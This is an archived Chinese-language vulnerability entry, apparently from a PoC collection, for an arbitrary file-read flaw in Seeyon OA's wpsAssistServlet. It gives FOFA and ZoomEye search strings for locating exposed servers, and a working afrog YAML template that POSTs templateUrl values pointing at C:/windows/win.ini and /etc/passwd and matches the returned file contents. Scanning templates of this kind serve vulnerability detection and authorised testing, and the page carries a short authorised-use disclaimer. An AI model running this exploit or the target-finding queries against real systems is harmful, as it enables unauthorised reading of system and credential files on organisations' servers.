---
title: 'seeyon-wpsassist-servlet-fileread: 致远OA存在任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 致远
product: seeyon wps assist servlet fileread
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-wpsassist-servlet-fileread.yaml
biupoc_url: https://poc.biu.life/ti/RNFaRkdPnX_SQSZNkbkmWhQLpJQYnIDGdTPz1WeZ53TIRWh-w95VNE-Qi2aybqcrK9PvRfv-ijNQRzFYZxupnxKI9Hl9J8lxmhnfTx6DSXA33vUsAT_Gk3HlyegH2ucN313yGw
references:
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20wpsAssistServlet%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2162635.html
- https://cn-sec.com/archives/2161627.html
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
---

# seeyon-wpsassist-servlet-fileread: 致远OA存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RNFaRkdPnX_SQSZNkbkmWhQLpJQYnIDGdTPz1WeZ53TIRWh-w95VNE-Qi2aybqcrK9PvRfv-ijNQRzFYZxupnxKI9Hl9J8lxmhnfTx6DSXA33vUsAT_Gk3HlyegH2ucN313yGw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：seeyon wps assist servlet fileread
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FOFA: app="致远互联-OA" && title="V8.0SP2"ZoomEye: app:"用友 致远OA"

## PoC

```yaml
id: seeyon-wpsassist-servlet-fileread

info:
  name: 致远OA存在任意文件读取漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    FOFA: app="致远互联-OA" && title="V8.0SP2"
    ZoomEye: app:"用友 致远OA"
  tags: seeyon,fileread
  created: 2023/10/31

rules:
  r0:
    request:
      method: POST
      path: /seeyon/wpsAssistServlet
      body: flag=template&templateUrl=C:/windows/win.ini
    expression: response.status == 200 && response.body.bcontains(b"bit app support") && response.body.bcontains(b"fonts") && response.body.bcontains(b"extensions")
  r1:
    request:
      method: POST
      path: /seeyon/wpsAssistServlet
      body: flag=template&templateUrl=/etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_seeyon-wpsassist-servlet-fileread-致远oa存在任意文件读取漏洞.yaml`](../../pocs/2025/2025_seeyon-wpsassist-servlet-fileread-致远oa存在任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-wpsassist-servlet-fileread.yaml
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20wpsAssistServlet%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2162635.html
- https://cn-sec.com/archives/2161627.html
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
